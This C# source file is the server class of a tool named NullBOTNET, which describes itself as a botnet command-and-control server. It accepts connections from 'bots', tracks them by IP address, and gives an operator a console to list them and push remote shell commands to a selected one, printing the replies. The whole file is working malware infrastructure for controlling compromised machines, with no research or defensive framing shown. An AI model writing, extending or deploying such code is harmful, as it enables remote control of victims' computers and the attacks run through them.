using System;
using System.Collections.Concurrent;
using System.Collections.Generic;
using System.Linq;
using System.Net;
using System.Net.Sockets;
using System.Text;
using System.Threading;
using System.Threading.Tasks;
using System.IO;
using NullBOTNET.Config;

namespace NullBOTNET.Core
{
    public class Server
    {
        private TcpListener _listener;
        private ConcurrentDictionary<string, TcpClient> _connectedClients;
        private CancellationTokenSource _cancellationTokenSource;
        private int _clientCounter = 0;

        public Server()
        {
            _connectedClients = new ConcurrentDictionary<string, TcpClient>();
            _cancellationTokenSource = new CancellationTokenSource();
        }

        public async Task Start()
        {
            try
            {
                _listener = new TcpListener(IPAddress.Any, ServerConfig.LISTEN_PORT);
                _listener.Start();
                Console.WriteLine($"NullBOTNET C2 Server listening on port {ServerConfig.LISTEN_PORT}...");

                _ = Task.Run(() => AcceptClientsAsync(_cancellationTokenSource.Token));

                await CommandConsoleLoop();
            }
            catch (Exception ex)
            {
                Console.WriteLine($"Server startup error: {ex.Message}");
            }
            finally
            {
                Stop();
            }
        }

        private async Task AcceptClientsAsync(CancellationToken cancellationToken)
        {
            while (!cancellationToken.IsCancellationRequested)
            {
                try
                {
                    TcpClient client = await _listener.AcceptTcpClientAsync(cancellationToken);
                    _clientCounter++;
                    string clientId = $"Bot_{_clientCounter} ({((IPEndPoint)client.Client.RemoteEndPoint).Address}:{((IPEndPoint)client.Client.RemoteEndPoint).Port})";
                    _connectedClients.TryAdd(clientId, client);
                    Console.WriteLine($"[{DateTime.Now}] New client connected: {clientId}");

                    _ = Task.Run(() => HandleClientCommunication(clientId, client, cancellationToken));
                }
                catch (OperationCanceledException)
                {
                    break;
                }
                catch (Exception ex)
                {
                    Console.WriteLine($"Error accepting client: {ex.Message}");
                }
            }
        }

        private async Task HandleClientCommunication(string clientId, TcpClient client, CancellationToken cancellationToken)
        {
            NetworkStream stream = client.GetStream();
            byte[] buffer = new byte[4096];
            StringBuilder dataBuilder = new StringBuilder();

            try
            {
                while (client.Connected && !cancellationToken.IsCancellationRequested)
                {
                    int bytesRead = await stream.ReadAsync(buffer, 0, buffer.Length, cancellationToken);
                    if (bytesRead == 0)
                    {
                        Console.WriteLine($"[{DateTime.Now}] Client disconnected: {clientId}");
                        RemoveClient(clientId);
                        break;
                    }

                    string receivedData = Encoding.UTF8.GetString(buffer, 0, bytesRead);
                    dataBuilder.Append(receivedData);

                    if (dataBuilder.ToString().Contains("<EOF>"))
                    {
                        string fullData = dataBuilder.ToString().Replace("<EOF>", "").Trim();
                        dataBuilder.Clear();
                        Console.WriteLine($"\n--- Response from {clientId} ---\n{fullData}\n------------------------------");
                        Console.Write("C2> ");
                    }
                }
            }
            catch (IOException ex) when (ex.InnerException is SocketException se && se.SocketErrorCode == SocketError.ConnectionReset)
            {
                Console.WriteLine($"[{DateTime.Now}] Client {clientId} forcibly disconnected.");
            }
            catch (OperationCanceledException)
            {
                Console.WriteLine($"[{DateTime.Now}] Communication with {clientId} cancelled.");
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[{DateTime.Now}] Error handling client {clientId}: {ex.Message}");
            }
            finally
            {
                RemoveClient(clientId);
                stream?.Close();
                client?.Close();
            }
        }

        private void RemoveClient(string clientId)
        {
            _connectedClients.TryRemove(clientId, out _);
            Console.WriteLine($"Client {clientId} removed from active list. Total active: {_connectedClients.Count}");
        }

        private async Task CommandConsoleLoop()
        {
            while (!_cancellationTokenSource.IsCancellationRequested)
            {
                Console.Write("C2> ");
                string command = Console.ReadLine();

                if (string.IsNullOrWhiteSpace(command))
                {
                    continue;
                }

                if (command.Equals("list", StringComparison.OrdinalIgnoreCase))
                {
                    ListClients();
                }
                else if (command.Equals("exit", StringComparison.OrdinalIgnoreCase))
                {
                    Console.WriteLine("Shutting down C2 server...");
                    _cancellationTokenSource.Cancel();
                    break;
                }
                else if (command.StartsWith("select ", StringComparison.OrdinalIgnoreCase))
                {
                    string clientIdToSelect = command.Substring("select ".Length).Trim();
                    await InteractWithClient(clientIdToSelect);
                }
                else
                {
                    Console.WriteLine("Unknown command. Use 'list' to see clients, 'select <clientId>' to interact, or 'exit' to quit.");
                }
            }
        }

        private void ListClients()
        {
            if (_connectedClients.IsEmpty)
            {
                Console.WriteLine("No active bots connected.");
                return;
            }

            Console.WriteLine("\n--- Connected Bots ---");
            foreach (var entry in _connectedClients)
            {
                Console.WriteLine($"- {entry.Key}");
            }
            Console.WriteLine("----------------------");
        }

        private async Task InteractWithClient(string clientId)
        {
            if (!_connectedClients.TryGetValue(clientId, out TcpClient client))
            {
                Console.WriteLine($"Bot '{clientId}' not found or disconnected.");
                return;
            }

            Console.WriteLine($"Interacting with bot: {clientId}. Type 'back' to return to C2 main console.");
            Console.WriteLine("Available commands: 'shell <command>', 'info', 'exit' (for bot).");

            NetworkStream stream = client.GetStream();

            while (client.Connected && !_cancellationTokenSource.IsCancellationRequested)
            {
                Console.Write($"{clientId}> ");
                string botCommand = Console.ReadLine();

                if (string.IsNullOrWhiteSpace(botCommand))
                {
                    continue;
                }

                if (botCommand.Equals("back", StringComparison.OrdinalIgnoreCase))
                {
                    Console.WriteLine($"Returning to C2 main console.");
                    break;
                }

                try
                {
                    byte[] commandBytes = Encoding.UTF8.GetBytes(botCommand + "<EOF>");
                    await stream.WriteAsync(commandBytes, 0, commandBytes.Length);
                    Console.WriteLine($"Command '{botCommand}' sent to {clientId}. Waiting for response...");
                }
                catch (Exception ex)
                {
                    Console.WriteLine($"Error sending command to {clientId}: {ex.Message}. Client might be disconnected.");
                    RemoveClient(clientId);
                    break;
                }
            }
        }

        public void Stop()
        {
            Console.WriteLine("Stopping C2 server...");
            _cancellationTokenSource.Cancel();

            _listener?.Stop();

            foreach (var clientEntry in _connectedClients)
            {
                clientEntry.Value.Close();
            }
            _connectedClients.Clear();
            Console.WriteLine("C2 Server stopped.");
        }
    }
}